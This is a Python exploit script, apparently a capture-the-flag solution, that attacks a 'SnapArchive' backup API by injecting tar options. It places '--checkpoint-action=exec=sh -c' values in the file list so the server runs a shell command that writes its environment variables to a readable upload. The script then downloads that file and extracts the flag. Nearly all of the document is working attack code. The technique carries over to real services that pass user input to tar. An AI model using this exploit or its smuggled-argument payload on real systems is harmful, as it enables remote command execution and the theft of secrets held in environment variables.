#!/usr/bin/env python3
import argparse
import http.client
import json
import re
from urllib.parse import urlparse


DEFAULT_TARGET = "http://k23cb3ed9be5ca4145b79cab0f5dab33a.playat.flagyard.com"


def request(conn, method, path, body=None, close=False):
    headers = {"connection": "close" if close else "keep-alive"}
    if body is not None:
        body = json.dumps(body)
        headers["content-type"] = "application/json"
        headers["content-length"] = str(len(body))
    conn.request(method, path, body=body, headers=headers)
    res = conn.getresponse()
    data = res.read()
    return res.status, data


def main():
    parser = argparse.ArgumentParser(description="Exploit SnapArchive tar option injection")
    parser.add_argument("target", nargs="?", default=DEFAULT_TARGET)
    args = parser.parse_args()

    target = urlparse(args.target if "://" in args.target else "http://" + args.target)
    port = target.port or (443 if target.scheme == "https" else 80)
    conn_cls = http.client.HTTPSConnection if target.scheme == "https" else http.client.HTTPConnection
    conn = conn_cls(target.hostname, port, timeout=15)

    out_name = "flag_out.txt"
    cmd = f"env > /tmp/data/uploads/{out_name} 2>&1"
    payload = {
        "archiveName": "snap_flag",
        "files": [
            "--checkpoint=1",
            f"--checkpoint-action=exec=sh -c {cmd!r}",
            "readme.txt",
        ],
    }

    status, data = request(conn, "POST", "/api/backup", payload)
    if status != 200:
        raise SystemExit(f"backup failed ({status}): {data.decode('latin1', 'replace')}")

    status, data = request(conn, "GET", f"/api/files/{out_name}", close=True)
    if status != 200:
        raise SystemExit(f"output read failed ({status}): {data.decode('latin1', 'replace')}")

    text = data.decode("latin1", "replace")
    match = re.search(r"FlagY\{[^}\r\n]+\}", text)
    if not match:
        raise SystemExit("flag not found in command output:\n" + text)
    print(f"[+] FLAG: {match.group(0)}")


if __name__ == "__main__":
    main()
